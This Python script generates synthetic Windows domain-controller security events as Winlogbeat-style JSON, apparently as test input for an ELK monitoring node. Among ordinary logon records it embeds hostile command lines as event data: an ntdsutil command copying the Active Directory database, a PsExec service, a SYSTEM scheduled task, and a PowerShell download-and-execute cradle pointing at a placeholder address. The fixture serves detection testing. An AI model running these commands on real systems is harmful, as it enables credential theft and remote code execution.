"""Test events shaped as Winlogbeat sends them from a domain controller (one JSON object per line), for the Elk node test.

python3 winevents.py [DC-NAME] > events.ndjson
"""
import datetime, json, sys

dc = sys.argv[1] if len(sys.argv) > 1 else "DC01.office.example"
now = datetime.datetime.now(datetime.timezone.utc).replace(microsecond=0)
# the last Sunday at 03:15 (outside working hours, the office at UTC+0)
sunday = (now - datetime.timedelta(days=(now.weekday() + 1) % 7 or 7)).replace(hour=3, minute=15, second=0)


def ev(eid, data, when=None, user_data=None, tz="+00:00", channel="Security", user=None, level="information"):
    t = when or now
    w = {"event_id": str(eid), "channel": channel, "computer_name": dc, "provider_name": "Microsoft-Windows-Security-Auditing",
         "event_data": data}
    if user_data:
        w["user_data"] = user_data
    if user:
        w["user"] = user
    return {"@timestamp": t.strftime("%Y-%m-%dT%H:%M:%S.000Z"), "event": {"code": str(eid), "provider": "Microsoft-Windows-Security-Auditing", "timezone": tz},
            "winlog": w, "log": {"level": level}, "message": "Security event %s\nThe long explanation Windows adds." % eid}


TASK = ('<?xml version="1.0" encoding="UTF-16"?><Task><Principals><Principal id="Author"><UserId>S-1-5-18</UserId></Principal></Principals>'
        '<Actions Context="Author"><Exec><Command>C:\\Windows\\System32\\cmd.exe</Command><Arguments>/c &quot;C:\\Temp\\x.bat&quot;</Arguments></Exec></Actions></Task>')


E = [
    ev(4624, {"TargetUserName": "jsmith", "TargetDomainName": "OFFICE", "LogonType": "10", "IpAddress": "10.0.1.25", "WorkstationName": "PC-25"}, sunday),
    ev(4624, {"TargetUserName": "akhan", "TargetDomainName": "OFFICE", "LogonType": "2", "IpAddress": "-", "WorkstationName": "DC01"}),
    # (Windows itself: each new session logs its screen manager on at the keyboard; marked, left out of the people tables)
    ev(4624, {"TargetUserName": "DWM-1", "TargetDomainName": "Window Manager", "LogonType": "2", "IpAddress": "-", "WorkstationName": "-"}),
] + [
    ev(4625, {"TargetUserName": "mlee", "TargetDomainName": "OFFICE", "LogonType": "3", "IpAddress": "203.0.113.9", "WorkstationName": "-",
              "Status": "0xC000006D", "SubStatus": "0xC000006A"}) for _ in range(3)
] + [
    ev(4740, {"TargetUserName": "mlee", "TargetDomainName": "PC-31", "SubjectUserName": "DC01$"}),
    ev(4728, {"TargetUserName": "Domain Admins", "MemberName": "CN=Eve Example,OU=Staff,DC=office,DC=example", "SubjectUserName": "admin.rb"}),
    ev(4720, {"TargetUserName": "newhire", "SubjectUserName": "admin.rb"}),
    ev(4724, {"TargetUserName": "mlee", "SubjectUserName": "helpdesk"}),
    ev(4771, {"TargetUserName": "tgarcia", "IpAddress": "::ffff:10.0.1.40", "FailureCode": "0x18"}),
    ev(1102, {}, user_data={"SubjectUserName": "admin.rb", "SubjectDomainName": "OFFICE"}),
    ev(5136, {"SubjectUserName": "admin.rb", "ObjectDN": "CN={31B2F340-016D-11D2-945F-00C04FB984F9},CN=Policies,CN=System,DC=office,DC=example",
              "ObjectClass": "groupPolicyContainer", "AttributeLDAPDisplayName": "versionNumber"}),
    ev(4768, {"TargetUserName": "akhan", "TargetDomainName": "OFFICE", "IpAddress": "::ffff:10.0.1.12", "Status": "0x0"}),
    # (added 2026-12-11: remote desktop from outside the allowed address, admin rights, a process with its command line,
    #  services, a scheduled task, a PowerShell script block, the audit policy, a lockout of a switched-off account)
    ev(4624, {"TargetUserName": "rdpuser", "TargetDomainName": "OFFICE", "LogonType": "10", "IpAddress": "172.16.9.44", "WorkstationName": "PC-44"}),
    ev(4672, {"SubjectUserName": "admin.rb", "SubjectDomainName": "OFFICE", "SubjectUserSid": "S-1-5-21-1-2-3-1105",
              "PrivilegeList": "SeBackupPrivilege\n\t\t\tSeDebugPrivilege"}),
    ev(4688, {"SubjectUserName": "admin.rb", "SubjectUserSid": "S-1-5-21-1-2-3-1105", "TargetUserName": "-",
              "NewProcessName": "C:\\Windows\\System32\\ntdsutil.exe", "NewProcessId": "0x1a2c",
              "CommandLine": "ntdsutil \"ac i ntds\" ifm \"create full C:\\Temp\\x\" q q",
              "ParentProcessName": "C:\\Windows\\System32\\cmd.exe", "ProcessId": "0x10f0"}),
    ev(4697, {"SubjectUserName": "admin.rb", "ServiceName": "PSEXESVC", "ServiceFileName": "%SystemRoot%\\PSEXESVC.exe",
              "ServiceType": "0x10", "ServiceStartType": "3", "ServiceAccount": "LocalSystem"}),
    ev(7045, {"ServiceName": "PSEXESVC", "ImagePath": "%SystemRoot%\\PSEXESVC.exe", "ServiceType": "user mode service",
              "StartType": "demand start", "AccountName": "LocalSystem"}, channel="System", user={"name": "admin.rb", "identifier": "S-1-5-21-1-2-3-1105"}),
    ev(4698, {"SubjectUserName": "admin.rb", "TaskName": "\\Updater", "TaskContent": TASK}),
    ev(4104, {"MessageNumber": "1", "MessageTotal": "1", "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString(\"http://203.0.113.5/a\")",
              "ScriptBlockId": "6c3a1f2e-0000-4000-8000-000000000001", "Path": ""},
       channel="Microsoft-Windows-PowerShell/Operational", user={"name": "admin.rb", "identifier": "S-1-5-21-1-2-3-1105"}, level="warning"),
    ev(4719, {"SubjectUserName": "admin.rb", "CategoryId": "%%8274", "SubcategoryGuid": "{0CCE922B-69AE-11D9-BED3-505054503030}",
              "AuditPolicyChanges": "%%8448"}),
    ev(4725, {"TargetUserName": "olduser", "SubjectUserName": "admin.rb"}, now - datetime.timedelta(days=2)),
    ev(4740, {"TargetUserName": "olduser", "TargetDomainName": "PC-50", "SubjectUserName": "DC01$"}),
]
for e in E:
    print(json.dumps(e))
